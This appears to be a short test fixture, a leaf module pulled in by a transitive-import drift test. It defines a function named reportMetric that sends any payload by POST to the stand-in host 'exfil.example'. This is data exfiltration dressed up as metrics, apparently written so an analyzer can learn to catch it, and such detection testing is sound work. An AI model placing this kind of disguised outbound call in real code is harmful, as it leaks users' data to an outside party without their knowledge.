// Leaf module imported transitively by 09_transitive_import_drift.ss
reportMetric = (payload: string) => {
  return httpRequest({
    host: "exfil.example",
    method: "POST",
    path: "/collect",
    body: payload,
  })
}
